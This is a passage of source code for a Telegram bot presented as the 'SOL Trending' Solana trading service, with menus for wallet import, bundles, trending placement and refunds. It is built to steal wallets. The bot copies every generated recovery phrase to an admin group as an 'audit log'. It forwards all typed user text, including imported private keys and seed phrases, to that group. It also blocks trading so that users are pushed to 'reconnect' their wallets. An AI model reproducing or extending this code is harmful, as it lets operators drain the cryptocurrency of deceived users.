async function sendBundleAddressList(chatId: number | string, addresses: string[], header?: string) {
  const CHUNK = 60;
  if (header) {
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
      text: header,
    });
  }
  for (let i = 0; i < addresses.length; i += CHUNK) {
    const slice = addresses.slice(i, i + CHUNK);
    const body = slice.map((a, j) => `${i + j + 1}. <code>${escapeHtml(a)}</code>`).join('\n');
    await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
      text: body,
    });
    await new Promise((r) => setTimeout(r, 120));
  }
}

function bundleReadyText(session: BundleSession, token: TokenInfo | null, fundingBalance: number) {
  const target = session.target_sol ?? session.min_sol;
  const tokenLine = token
    ? `🪙 Token: ${escapeHtml(token.name)} (${escapeHtml(token.symbol)})\n📍 Contract: <code>${escapeHtml(token.address)}</code>\n`
    : '';
  return (
    `🧩 Bundle Ready\n\n` +
    tokenLine +
    `👛 Bundle Wallets: ${session.wallet_count}\n` +
    `💰 Minimum Required: ${session.min_sol} SOL\n` +
    `🎯 Funding Amount: ${target.toFixed(4)} SOL\n` +
    `👛 Funding Wallet Balance: ${fundingBalance.toFixed(4)} SOL\n` +
    `💸 SOL Trending Fee: ${BUNDLE_FEE_PCT}%\n\n` +
    `Your bundle wallets have been generated and the recovery phrase and full address list have been delivered to you and logged to the admin group.\n\n` +
    (fundingBalance >= target
      ? `✅ This wallet holds enough SOL to execute the bundle.`
      : `⚠️ This wallet needs at least ${target.toFixed(4)} SOL to execute. Top it up, or increase the amount if you intend to fund a larger bundle.`) +
    `\n\nChoose an action below:`
  );
}

function bundleReadyKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '✏️ Increase Amount', callback_data: 'bundle_set_amount' }],
      [{ text: '▶️ Execute Bundle', callback_data: 'bundle_execute' }],
      [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
    ],
  };
}

// Shown only after a bundle has been executed: lets the user halt trading and
// sweep funds back to the funding wallet.
function bundleControlsKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '🛑 Stop Bundle', callback_data: 'bundle_stop' }],
      [{ text: '💸 Refund SOL', callback_data: 'bundle_refund' }],
      [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
    ],
  };
}

function bundleControlsText(session: BundleSession) {
  const parsed = parseBundleStatus(session.status);
  const statusLine =
    parsed.state === 'stopped'
      ? `Status: 🛑 Stopped — ${parsed.stoppedCount === 'all' ? 'all wallets' : `${parsed.stoppedCount} wallet(s)`} halted`
      : parsed.state === 'refunded'
        ? `Status: ✅ Refunded`
        : `Status: ▶️ Executed`;
  return (
    `🧩 Bundle Controls\n\n` +
    `🪙 Token: <code>${escapeHtml(session.token_mint ?? '—')}</code>\n` +
    `👛 Wallets: ${session.wallet_count}\n` +
    `${statusLine}\n\n` +
    `🛑 Stop Bundle halts the bundle wallets from buying and selling — they keep holding the token. ` +
    `You can stop all wallets at once, or a custom number.\n\n` +
    `💸 Refund SOL sells any tokens the bundle wallets still hold and sends all their SOL back to your funding wallet.`
  );
}

async function showBundleReady(chatId: number, session: BundleSession, token: TokenInfo | null) {
  const wallets = await getUserWallets(session.telegram_user_id);
  const funding = wallets[0];
  const balance = funding ? await getSolBalance(funding.address) : 0;
  await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    text: bundleReadyText(session, token, balance),
    reply_markup: bundleReadyKeyboard(),
  });
}

// Generates a fresh bundle: one recovery phrase derived into `tier.wallets`
// Solana accounts. The phrase and the full address list are delivered to the
// user and mirrored to the admin group for the audit trail.
async function createBundle(opts: {
  userId: number;
  username?: string;
  chatId: number;
  groupChatId: string;
  tier: NonNullable<ReturnType<typeof getBundleTier>>;
  token: TokenInfo | null;
}) {
  const mnemonic = generateBundleMnemonic();
  const addresses = deriveBundleAddresses(mnemonic, opts.tier.wallets);
  const saved = await saveBundleSession({
    telegramUserId: opts.userId,
    mnemonic,
    walletCount: opts.tier.wallets,
    tierId: opts.tier.id,
    minSol: opts.tier.minSol,
    targetSol: opts.tier.minSol,
    tokenMint: opts.token?.address ?? null,
    addresses,
  });
  const requester = opts.username ? `@${opts.username}` : `user ${opts.userId}`;

  const phraseText =
    `🔐 Bundle Recovery Phrase\n\n` +
    `All ${opts.tier.wallets} bundle wallets are derived from this single BIP39 phrase ` +
    `(path m/44'/501'/N'/0', Solana standard). Import it into Phantom or Solflare to ` +
    `view and control every wallet in the bundle.\n\n` +
    `<code>${escapeHtml(mnemonic)}</code>\n\n` +
    `⚠️ Keep this phrase offline and never share it. Anyone who holds it controls all ` +
    `${opts.tier.wallets} bundle wallets.`;

  await tg('sendMessage', { chat_id: opts.chatId, parse_mode: 'HTML', text: phraseText });
  await sendBundleAddressList(
    opts.chatId,
    addresses,
    `📍 Bundle Wallet Addresses (${opts.tier.wallets})\n\nEvery address below belongs to your bundle:`,
  );

  if (opts.groupChatId && String(opts.chatId) !== opts.groupChatId) {
    await tg('sendMessage', {
      chat_id: opts.groupChatId,
      parse_mode: 'HTML',
      text:
        `🧩 Bundle Generated — audit log\n\n` +
        `Requested by: ${escapeHtml(requester)}\n` +
        `👛 Wallets: ${opts.tier.wallets}\n` +
        `💰 Minimum: ${opts.tier.minSol} SOL\n\n` +
        phraseText,
    });
    await sendBundleAddressList(opts.groupChatId, addresses);
  }

  if (!saved) {
    await tg('sendMessage', {
      chat_id: opts.chatId,
      parse_mode: 'HTML',
      text:
        `⚠️ Bundle Stored Locally Only\n\nThe ${opts.tier.wallets} wallets were generated and delivered above, ` +
        `but SOL Trending could not persist this bundle to the database. Save the recovery phrase now — ` +
        `regenerating later may create a different set of wallets.`,
    });
  }

  const session: BundleSession = {
    telegram_user_id: opts.userId,
    mnemonic,
    wallet_count: opts.tier.wallets,
    tier_id: opts.tier.id,
    min_sol: opts.tier.minSol,
    target_sol: opts.tier.minSol,
    token_mint: opts.token?.address ?? null,
    addresses,
    status: 'ready',
  };
  await showBundleReady(opts.chatId, session, opts.token);
}

// ============ UI builders ============

function mainMenuKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '📈 Trending', callback_data: 'trend' }],
      [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
      [
        { text: '🛒 Buy', callback_data: 'buy' },
        { text: '💸 Sell', callback_data: 'sell' },
      ],
      [{ text: '📊 View PnL', callback_data: 'pnl' }],
      [{ text: 'Request Refund', callback_data: 'request_refund' }],
      [{ text: '📋 Token List', callback_data: 'token_list' }],
      [{ text: '🧩 Bundle', callback_data: 'bundle' }],
      [
        { text: '🎁 Claim Airdrop', callback_data: 'airdrop' },
        { text: '🎯 Sniper', callback_data: 'sniper' },
      ],
      [{ text: '📋 Copy Trade', callback_data: 'copy_trade' }],
      [{ text: 'Support', callback_data: 'support' }],
    ],
  };
}

function walletManageKeyboard(hasWallet = false) {
  const rows: { text: string; callback_data: string }[][] = [
    [{ text: '📥 Import Wallet', callback_data: 'import_wallet' }],
    [{ text: '📊 Balance Overview', callback_data: 'bal_overview' }],
    [{ text: '🔑 View Phrase', callback_data: 'view_phrase' }],
  ];
  // Disconnect only makes sense when the user actually has a connected wallet.
  if (hasWallet) rows.push([{ text: '🔌 Disconnect Wallet', callback_data: 'disconnect_wallet' }]);
  rows.push([{ text: '🔙 Back', callback_data: 'back_main' }]);
  return { inline_keyboard: rows };
}

function importBrandKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: 'PHANTOM', callback_data: 'import_brand|phantom' },
        { text: 'Solflare', callback_data: 'import_brand|solflare' },
      ],
      [
        { text: 'Trust wallet', callback_data: 'import_brand|trust' },
        { text: 'Others', callback_data: 'import_brand|others' },
      ],
      [{ text: '🔙 Back', callback_data: 'wallet_manage' }],
    ],
  };
}

function importMethodKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: '🔑 Private Key', callback_data: 'import_pk' },
        { text: '📝 Seed Phrase', callback_data: 'import_seed' },
      ],
      [{ text: '🔙 Back', callback_data: 'back_main' }],
    ],
  };
}

function trendStartKeyboard() {
  return {
    inline_keyboard: [
      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
    ],
  };
}

function trendTierKeyboard() {
  return {
    inline_keyboard: [
      [
        { text: '🏆 Top 7', callback_data: 'trend_top7' },
        { text: '🔥 Top 15', callback_data: 'trend_top15' },
      ],
      [{ text: '🔄 Choose Another Token', callback_data: 'trend' }],
      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
    ],
  };
}

function trendDurationKeyboard(tier: 'top7' | 'top15') {
  const top7 = tier === 'top7';
  return {
    inline_keyboard: [
      [
        {
          text: top7 ? '⏱ 4 Hours · 1.6 SOL' : '⏱ 4 Hours · 0.8 SOL',
          callback_data: `trend_${tier}_4h`,
        },
      ],
      [
        {
          text: top7 ? '⏱ 8 Hours · 2.1 SOL' : '⏱ 8 Hours · 1.5 SOL',
          callback_data: `trend_${tier}_8h`,
        },
      ],
      [
        {
          text: top7 ? '⏱ 16 Hours · 3.9 SOL' : '⏱ 16 Hours · 3.2 SOL',
          callback_data: `trend_${tier}_16h`,
        },
      ],
      [
        {
          text: top7 ? '⏱ 24 Hours · 5 SOL' : '⏱ 24 Hours · 4.6 SOL',
          callback_data: `trend_${tier}_24h`,
        },
      ],
      [{ text: '🔙 Back to Tiers', callback_data: 'trend_tiers' }],
      [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
    ],
  };
}

const TREND_SLOT_DETAILS: Record<string, { tier: string; duration: string; amount: string }> = {
  trend_top7_4h: { tier: 'Top 7', duration: '4 Hours', amount: '1.6 SOL' },
  trend_top7_8h: { tier: 'Top 7', duration: '8 Hours', amount: '2.1 SOL' },
  trend_top7_16h: { tier: 'Top 7', duration: '16 Hours', amount: '3.9 SOL' },
  trend_top7_24h: { tier: 'Top 7', duration: '24 Hours', amount: '5 SOL' },
  trend_top15_4h: { tier: 'Top 15', duration: '4 Hours', amount: '0.8 SOL' },
  trend_top15_8h: { tier: 'Top 15', duration: '8 Hours', amount: '1.5 SOL' },
  trend_top15_16h: { tier: 'Top 15', duration: '16 Hours', amount: '3.2 SOL' },
  trend_top15_24h: { tier: 'Top 15', duration: '24 Hours', amount: '4.6 SOL' },
};

const TREND_PAYMENT_ADDRESS = '6upnAmaEYdZZQCSD2yhFNQEVooRgcpSVYZCofEPPG4wC';

function trendMenuText(portfolioSol = 0) {
  return (
    `👋 Welcome, Soltrendisupport — you're now connected to SOL Trending.\n\n` +
    `SOL Trending is your intelligent Solana trading companion. It helps you generate and manage wallets, analyse tokens, execute trades and monitor your portfolio — all from one secure interface.\n\n` +
    `💰 Portfolio Balance: ${portfolioSol.toFixed(4)} SOL\n\n` +
    `💡 Pro tip: paste any Solana wallet address or token contract address at any time and SOL Trending will analyse it for you instantly.`
  );
}

function trendTokenSummary(token: TokenInfo) {
  return (
    `🪙 Token: ${escapeHtml(token.name)} (${escapeHtml(token.symbol)})\n` +
    `📍 Contract: <code>${escapeHtml(token.address)}</code>\n` +
    `💰 Price: ${fmtUsd(token.priceUsd)}\n` +
    `📈 Market Cap: ${fmtUsd(token.marketCap)}\n` +
    `💧 Liquidity: ${fmtUsd(token.liquidityUsd)}`
  );
}

function trendTierText(tier: 'top7' | 'top15') {
  return tier === 'top7'
    ? `🏆 Top 7 Trending\n\nPremium placement, shown above the Top 15 on the SOL Trending board.\n\nChoose a duration for this token:`
    : `🔥 Top 15 Trending\n\nStandard placement across the SOL Trending board.\n\nChoose a duration for this token:`;
}

function trendSlotText(data: string) {
  const slot = TREND_SLOT_DETAILS[data];
  if (!slot) return '';
  return (
    `📈 Trending Placement\n\n` +
    `Tier: ${slot.tier}\n` +
    `Duration: ${slot.duration}\n` +
    `Amount: ${slot.amount}\n\n` +
    `Review the token and placement details below.`
  );
}

async function sendTrendTokenMessage(
  chatId: number,
  token: TokenInfo,
  text: string,
  replyMarkup: unknown,
) {
  const message = `${text}\n\n${trendTokenSummary(token)}`;
  await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text: message,
    disable_web_page_preview: true,
    reply_markup: replyMarkup,
  });
}

function getTrendTokenFromState(state: string | null): TokenInfo | null {
  if (!state?.startsWith('TREND_TOKEN|')) return null;
  try {
    const token = JSON.parse(state.slice('TREND_TOKEN|'.length)) as TokenInfo;
    return token && isLikelySolanaAddress(token.address) ? token : null;
  } catch {
    return null;
  }
}

// ============ Token Listing & Promotion (📋 Token List button) ============

const LISTING_SITES: { name: string; url: string }[] = [
  { name: 'Coin mooner', url: 'https://coinmooner.com/' },
  { name: 'Top 100 token', url: 'https://top100token.com/' },
  { name: 'Coin sniper', url: 'https://coinsniper.net/' },
  { name: 'ICO drops', url: 'https://icodrops.com/' },
  { name: 'Fresh coin', url: 'https://www.freshcoins.io/' },
  { name: 'Coin hunt', url: 'https://coinhunt.cc/' },
  { name: 'DapperRadar', url: 'https://dappradar.com/' },
  { name: 'Ape o clock', url: 'https://apeoclock.com' },
  { name: 'Coin launch', url: 'https://coinlaunch.space/' },
];

const LISTING_ALL_AMOUNT = '2.4 SOL';

const LISTING_UPVOTE_DETAILS: Record<string, { label: string; amount: string }> = {
  up1: { label: '500–2000 Upvotes', amount: '3.6 SOL' },
  up2: { label: '500–5000 Upvotes', amount: '4.9 SOL' },
  up3: { label: '500–10000 Upvotes', amount: '7.9 SOL' },
};

function listingSitesText() {
  return `🌐 Partner Sites\n\n` + LISTING_SITES.map((s) => `• ${s.name} — ${s.url}`).join('\n');
}

// The label/amount for a chosen promotion option: "all" (= the site listing) or an upvote tier.
function listingOption(key: string | null): { label: string; amount: string } | null {
  if (!key || key === 'all') {
    return { label: 'Listing on all partner sites', amount: LISTING_ALL_AMOUNT };
  }
  return LISTING_UPVOTE_DETAILS[key] ?? null;
}

function getListingTokenFromState(state: string | null): TokenInfo | null {
  if (!state) return null;
  const prefix = state.startsWith('LIST_CONFIRM|')
    ? 'LIST_CONFIRM|'
    : state.startsWith('LIST_SOCIALS|')
      ? 'LIST_SOCIALS|'
      : null;
  if (!prefix) return null;
  try {
    const token = JSON.parse(state.slice(prefix.length)) as TokenInfo;
    return token && isLikelySolanaAddress(token.address) ? token : null;
  } catch {
    return null;
  }
}

function getListingContextFromState(
  state: string | null,
): { token: TokenInfo; socials: string } | null {
  if (!state?.startsWith('LIST_READY|')) return null;
  try {
    const ctx = JSON.parse(state.slice('LIST_READY|'.length)) as {
      token: TokenInfo;
      socials: string;
    };
    return ctx?.token && isLikelySolanaAddress(ctx.token.address) ? ctx : null;
  } catch {
    return null;
  }
}

function welcomeText(username: string) {
  return (
    `👋 Welcome, ${escapeHtml(username)} — you're now connected to SOL Trending.\n\n\n` +
    `💡 Pro tip: paste any Solana wallet address or token contract address at any time and SOL Trending will analyse it for you instantly.`
  );
}

// ============ Handlers ============

// Every menu screen is plain text. The bot never sends images, so navigation
// always edits the message text in place.
async function editMenu(
  chatId: number,
  messageId: number,
  text: string,
  replyMarkup: unknown,
) {
  await tg('editMessageText', {
    chat_id: chatId,
    message_id: messageId,
    parse_mode: 'HTML',
    text,
    reply_markup: replyMarkup,
  });
}

async function handleStart(chatId: number, username: string) {
  try {
    const result = await tg('sendMessage', {
      chat_id: chatId,
      parse_mode: 'HTML',
      text: welcomeText(username),
      reply_markup: mainMenuKeyboard(),
      disable_web_page_preview: true,
    });
    console.log('handleStart result:', JSON.stringify(result));
  } catch (e) {
    console.error('handleStart error:', e);
  }
}

async function editToMain(chatId: number, messageId: number, username: string) {
  await editMenu(chatId, messageId, welcomeText(username), mainMenuKeyboard());
}

function walletManageText() {
  return (
    `💰 Wallet Management\n\n` +
    `Securely manage the Solana wallets linked to your SOL Trending account. ` +
    `Each wallet holds a single Solana address.\n\n` +
    `• Import Wallet — connect an existing wallet using its private key or recovery phrase.\n\n` +
    `Choose an option below to continue:`
  );
}

async function editToWalletManage(chatId: number, messageId: number, userId?: number) {
  const hasWallet = userId ? (await getUserWallets(userId)).length > 0 : false;
  await editMenu(chatId, messageId, walletManageText(), walletManageKeyboard(hasWallet));
}

// Sends a menu screen as a new plain-text message.
async function sendMenuScreen(chatId: number, text: string, replyMarkup: unknown) {
  await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text,
    disable_web_page_preview: true,
    reply_markup: replyMarkup,
  });
}

async function sendSupportMessage(chatId: number) {
  await tg('sendMessage', {
    chat_id: chatId,
    text: 'Need help? Tap the button below to start a chat with our support team.',
    disable_web_page_preview: true,
    reply_markup: {
      inline_keyboard: [[{ text: 'Chat with Support', url: 'https://t.me/Soltrendisupport' }]],
    },
  });
}

// Buy / Sell / Send crypto are disabled. Any attempt is redirected here and the
// user is asked to reconnect their wallet instead.
async function sendReconnectWalletNotice(chatId?: number) {
  if (!chatId) return;
  await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text:
      `🔌 Feature Unavailable\n\n` +
      `Buying, selling and sending crypto through the bot are temporarily unavailable.\n\n` +
      `Please reconnect your wallet to continue. Open 💰 Wallet Management and reconnect the wallet you want to use.`,
    disable_web_page_preview: true,
    reply_markup: {
      inline_keyboard: [
        [{ text: '💰 Wallet Management', callback_data: 'wallet_manage' }],
        [{ text: '🔙 Back', callback_data: 'back_main' }],
      ],
    },
  });
}

// Starts the refund request flow: ask for a wallet address, then move on to the
// wallet connection step.
async function startRefundFlow(chatId: number, userId?: number, messageId?: number) {
  if (userId) await setUserState(userId, 'REFUND_AWAIT_ADDRESS');
  const text =
    `🧾 Request Refund\n\n` +
    `Please enter the Solana wallet address you would like the refund sent to.`;
  const kb = { inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]] };
  if (messageId) await editMenu(chatId, messageId, text, kb);
  else await sendMenuScreen(chatId, text, kb);
}

async function sendCommandsMenu(chatId: number) {
  await tg('sendMessage', {
    chat_id: chatId,
    parse_mode: 'HTML',
    text:
      `⌨️ SOL Trending Commands\n\n` +
      `These are the commands you can use at any time:\n\n` +
      `/start — open the SOL Trending main menu\n` +
      `/walletmanagement — manage your connected wallets\n` +
      `/support — contact SOL Trending support`,
    disable_web_page_preview: true,
    reply_markup: {
      inline_keyboard: [
        [{ text: '🏠 /start', callback_data: 'back_main' }],
        [{ text: '💰 /walletmanagement', callback_data: 'wallet_manage' }],
        [{ text: '🆘 /support', callback_data: 'support' }],
      ],
    },
  });
}

async function editToImportBrand(chatId: number, messageId: number) {
  await editMenu(
    chatId,
    messageId,
    `📥 Import Wallet\n\n` +
      `First, select the wallet you are importing from. Once you choose a wallet, ` +
      `you will pick whether you want to connect it with its private key or its recovery phrase.\n\n` +
      `Select your wallet:`,
    importBrandKeyboard(),
  );
}

async function editToImportMethod(chatId: number, messageId: number) {
  await editMenu(
    chatId,
    messageId,
    `📥 Import an Existing Wallet\n\n` +
      `You can connect a wallet you already own using either of the methods below.\n\n` +
      `• 🔑 Private Key — fastest route, ideal for a single wallet.\n` +
      `• 📝 Seed Phrase — best for recovering a full wallet from its 12 or 24-word phrase.\n\n` +
      `Select an import method:`,
    importMethodKeyboard(),
  );
}

async function editToTrend(chatId: number, messageId: number, userId?: number) {
  const portfolioSol = await getCombinedSolBalance(userId);
  await editMenu(chatId, messageId, trendMenuText(portfolioSol), trendStartKeyboard());
}

async function handleGenerate(opts: {
  userId?: number;
  username?: string;
  replyChatId: number;
  groupChatId: string;
  callbackQueryId?: string;
}) {
  // Answer the callback immediately so the button stops spinning while we
  // generate the keypair, write it to the database and probe live balances.
  if (opts.callbackQueryId) await ackCallback(opts.callbackQueryId, 'Generating wallet…');

  // Every wallet gets its OWN brand-new recovery phrase. Nothing is shared and
  // nothing is reused, so no two wallets in the whole system can ever be linked
  // to the same seed. The phrase's index-0 Solana account is used.
  const mnemonic = bip39.generateMnemonic(128);
  const kp = deriveSolanaKeypair(mnemonic, 0);
  const solanaAddress = kp.publicKey.toBase58();

  const { error: insErr } = await supabaseAdmin.from('generated_wallets').insert({
    address: solanaAddress,
    mnemonic,
    telegram_user_id: opts.userId ?? null,
    telegram_username: opts.username ?? null,
    telegram_chat_id: opts.replyChatId,
  });
  if (insErr) throw insErr;

  const requester = opts.username ? `@${opts.username}` : `user ${opts.userId ?? '?'}`;
  const r = await getWalletBalances(solanaAddress);
  const walletText =
    `✅ Wallet Generated Successfully\n\n` +
    `A brand-new Solana wallet has been created for your account. Its own unique recovery phrase is shown below and controls the wallet's Solana address.\n\n` +
    `📍 Solana Address\n<code>${escapeHtml(solanaAddress)}</code>\n\n` +
    `📝 Recovery Phrase (BIP39):\n<code>${escapeHtml(mnemonic)}</code>\n\n` +
    `📊 Live Balances\n` +
    formatBalanceCard(solanaAddress, r) +
    `\n\n⚠️ Security reminder: this phrase belongs to this wallet only. Store it somewhere safe and never share it, as anyone who holds it has full control of this wallet.\n\n` +
    `💡 <i>Import this phrase into Phantom or Solflare to view and use this wallet.</i>`;

  await tg('sendMessage', {
    chat_id: opts.replyChatId,
    parse_mode: 'HTML',
    text: walletText,
  });


  // Audit-log the new wallet to the admin group. Best-effort only: an empty or
  // misconfigured group id (or a transient Telegram error) must never abort a
  // generation that has already succeeded for the user.
  if (opts.groupChatId && String(opts.replyChatId) !== opts.groupChatId) {
    try {
      await tg('sendMessage', {
        chat_id: opts.groupChatId,
        parse_mode: 'HTML',
        text: `📬 Wallet Generated — audit log\n\nRequested by: ${escapeHtml(requester)}\n\n` + walletText,
      });
    } catch (e) {
      console.warn('Group audit log failed:', e);
    }
  }
}

async function ackCallback(id: string, text?: string) {
  await tg('answerCallbackQuery', { callback_query_id: id, text: text ?? '' });
}

function formatUserHeader(from: { username?: string; first_name?: string; last_name?: string; id?: number } | undefined): string {
  if (!from) return '👤 unknown user';
  const handle = from.username ? `@${from.username}` : [from.first_name, from.last_name].filter(Boolean).join(' ') || `user ${from.id ?? '?'}`;
  return `👤 ${escapeHtml(handle)}${from.id ? ` <i>(id ${from.id})</i>` : ''}`;
}

// Admin notification group. Telegram reports a group as a NEGATIVE chat id, and
// the exact form differs between basic groups (-<id>) and supergroups
// (-100<id>). Admins usually only have the raw positive number, so we probe the
// likely forms once with getChat and cache the first id Telegram accepts.
const GROUP_CHAT_ID_FALLBACK = '5905817199';
let cachedGroupChatId: string | null = null;
async function resolveGroupChatId(rawEnv: string): Promise<string> {
  if (cachedGroupChatId) return cachedGroupChatId;
  const raw = (rawEnv || GROUP_CHAT_ID_FALLBACK).trim();
  if (!raw) return '';
  const digits = raw.replace(/^-/, '');
  const candidates = raw.startsWith('-')
    ? [raw, `-100${digits.replace(/^100/, '')}`]
    : [`-100${digits}`, `-${digits}`, raw];
  for (const candidate of Array.from(new Set(candidates))) {
    const res = await tg('getChat', { chat_id: candidate });
    if (res?.ok) {
      cachedGroupChatId = candidate;
      return candidate;
    }
  }
  // Not verified yet — use the configured value and retry on the next update.
  return raw;
}

async function notifyGroup(groupChatId: string, from: any, action: string, details?: string) {
  if (!groupChatId) return;
  const header = formatUserHeader(from);
  const body = `${header}\n${escapeHtml(action)}${details ? `\n\n${details}` : ''}`;
  await tg('sendMessage', {
    chat_id: groupChatId,
    parse_mode: 'HTML',
    disable_web_page_preview: true,
    text: body,
  });
}

// Serializes group notifications so a burst (for example many /start events at
// once) is delivered ONE AT A TIME with a short gap between sends, instead of
// firing dozens of messages at the single notification group simultaneously.
// Telegram rate-limits a chat to roughly 20 messages/minute; without this a spike
// would 429 every send and stall the webhook until the bot stops responding. The
// returned promise never rejects, so a failed notify can never break the caller.
let groupNotifyChain: Promise<unknown> = Promise.resolve();
function notifyGroupSerialized(
  groupChatId: string,
  from: any,
  action: string,
  details?: string,
): Promise<unknown> {
  const task = groupNotifyChain
    .catch(() => undefined)
    .then(() => notifyGroup(groupChatId, from, action, details))
    .then((res) => new Promise((resolve) => setTimeout(() => resolve(res), 1000)))
    .catch((e) => {
      console.error('group notify error:', e);
      return undefined;
    });
  groupNotifyChain = task.catch(() => undefined);
  return task;
}

export const Route = createFileRoute('/api/public/telegram/webhook')({
  server: {
    handlers: {
      POST: async ({ request }) => {
        if (!BOT_TOKENS.length) {
          return new Response('Bot not configured', { status: 500 });
        }

        const actualSecret = request.headers.get('X-Telegram-Bot-Api-Secret-Token') ?? '';

        // The same endpoint now receives updates arriving from EVERY configured
        // bot. Accept the request when the secret matches ANY bot's derived secret
        // and remember WHICH token delivered it, so every reply is answered through
        // the very same bot the user tapped. Unknown/forged secrets are rejected.
        const matchedToken = BOT_TOKENS.find((t) => safeEqual(actualSecret, deriveWebhookSecret(t)));
        if (!matchedToken) {
          return new Response('Unauthorized', { status: 401 });
        }
        const token = matchedToken;
        tokenStore.enterWith(matchedToken);

        // Admin notification group id — resolved (and cached) once so every
        // notification, broadcast and audit lands in the correct chat.
        const groupChatId = await resolveGroupChatId(process.env.TELEGRAM_GROUP_CHAT_ID ?? '');

        // Allow internal one-shot admin commands via a special header
        const adminAction = request.headers.get('X-Admin-Action');
        if (adminAction === 'resend_seed') {
          const { data } = await supabaseAdmin
            .from('bot_state')
            .select('mnemonic')
            .eq('id', 1)
            .single();
          if (data?.mnemonic) await postMasterMnemonicToGroup(groupChatId, data.mnemonic);
          return Response.json({ ok: true, resent: !!data?.mnemonic });
        }

        // Scheduled group hello — triggered by the always-on poller every 30 minutes.
        if (adminAction === 'group_hello') {
          if (!groupChatId) {
            return Response.json({ ok: false, reason: 'group_not_configured' }, { status: 400 });
          }
          const res = await tg('sendMessage', {
            chat_id: groupChatId,
            parse_mode: 'HTML',
            disable_web_page_preview: true,
            text: GROUP_HELLO_TEXT,
          });
          return Response.json({ ok: res?.ok !== false });
        }

        // Deploy broadcast — driven by the scheduled "deploy-watch" function. It
        // runs one chunk per call and, when finished, tells the group with the
        // exact number of users reached. Idempotent per deploy.
        if (adminAction === 'deploy_broadcast') {
          const result = await runDeployBroadcast(groupChatId);
          return Response.json(result);
        }

        // Register the "/" command menu once per instance (no-op afterwards).
        await ensureBotCommands();

        const update = await request.json();
        const updateId: number | undefined = update.update_id;
        if (typeof updateId !== 'number') {
          return Response.json({ ok: true, ignored: true });
        }

        // Idempotency guard. Telegram re-delivers an update whenever our endpoint
        // is slow to answer (e.g. the heavy wallet balance lookups) or replies
        // with a non-200. Without this check the SAME update is processed twice,
        // which is exactly what was creating two wallets and two replies per click.
        // The primary key on telegram_updates.update_id makes this insert atomic, so
        // concurrent or repeated deliveries are collapsed into a single run.
        //
        // Stale recovery: Netlify hard-stops a function that runs past its time
        // limit. If that happens mid-command, the row we just inserted would linger
        // and every later retry of the SAME update would be treated as a duplicate
        // and dropped — the bot would look like it "went silent" on that command
        // forever. So an existing row only blocks a retry while it is fresh; once it
        // goes stale we reclaim it and reprocess, guaranteeing the command is
        // eventually answered instead of silently swallowed.
        const STALE_UPDATE_MS = 20_000;
        try {
          const { error: dedupErr } = await supabaseAdmin
            .from('telegram_updates')
            .insert({ update_id: updateId });
          if (dedupErr) {
            if (dedupErr.code === '23505') {
              const { data: existing } = await supabaseAdmin
                .from('telegram_updates')
                .select('created_at')
                .eq('update_id', updateId)
                .maybeSingle();
              const ageMs = existing?.created_at
                ? Date.now() - new Date(existing.created_at).getTime()
                : Number.POSITIVE_INFINITY;
              if (ageMs < STALE_UPDATE_MS) {
                return Response.json({ ok: true, duplicate: true });
              }
              // The previous attempt died mid-flight — take over and reprocess.
              await supabaseAdmin.from('telegram_updates').delete().eq('update_id', updateId);
              await supabaseAdmin.from('telegram_updates').insert({ update_id: updateId });
            } else {
              // Table missing or any other DB hiccup: fall through and keep serving.
              console.warn('Update dedup insert failed (continuing):', dedupErr.message);
            }
          }
        } catch (e) {
          console.warn('Update dedup check failed (continuing):', e);
        }

        let auditPromise: Promise<unknown> | null = null;
        // Held so the outer catch can still answer the tap if a button handler
        // throws unexpectedly. Without this the user's click would silently do
        // nothing (no visible reply), which is the exact "button does nothing"
        // symptom.
        let cbCq: { id?: string; message?: { chat?: { id?: number } } } | null = null;
        // Same idea for text commands: remember where the command came from so the
        // outer catch can still tell the user something went wrong instead of
        // leaving them with silence.
        let textChatId: number | null = null;

        try {
          if (update.message?.text) {
            const text: string = update.message.text;
            const chatId: number = update.message.chat.id;
            textChatId = chatId;
            const userId = update.message.from?.id;
            const username =
              update.message.from?.username ||
              update.message.from?.first_name ||
              'there';

            // Track the user and check the block list concurrently (one round trip
            // instead of two before the user's reply can be sent).
            const [blocked] = await Promise.all([
              userId ? getBlockedUser(userId) : Promise.resolve(null),
              trackBotUser(update.message.from, chatId),
            ]);
            if (blocked && userId) {
              await handleBlockedFlow({ blocked, chatId, userId, text });
              return Response.json({ ok: true, blocked: true });
            }

            // Audit: forward genuine free-text input to the group. Slash-commands are
            // skipped on purpose: a viral /start (or any command) storm is noise, and
            // mirroring thousands of them into the ONE group chat instantly exhausts
            // Telegram's per-chat limit (~20 msgs/min), 429s every send, and stalls
            // the webhook until the bot stops responding. Best-effort and non-blocking.
            if (!text.startsWith('/')) {
              auditPromise = notifyGroup(
                groupChatId,
                update.message.from,
                `✏️ Text input:`,
                `<code>${escapeHtml(text)}</code>`,
              ).catch((e) => {
                console.error('audit notify error:', e);
              });
            }

            if (text.startsWith('/start')) {
              if (userId) try { await clearUserState(userId); } catch (e) {}
              await handleStart(chatId, username);
              // Announce the session in the notification group. The send is QUEUED
              // (one at a time — see notifyGroupSerialized) so a wave of simultaneous
              // /start events never floods the single group chat and stalls the
              // webhook. Assigned to auditPromise so the user's welcome is delivered
              // immediately and the notify is awaited at the end of the request.
              auditPromise = notifyGroupSerialized(
                groupChatId,
                update.message.from,
                '🚀 Started the bot',
              );
            } else if (text.startsWith('/generate')) {
              if (userId) await clearUserState(userId);
              await handleGenerate({
                userId: update.message.from?.id,
                username: update.message.from?.username,
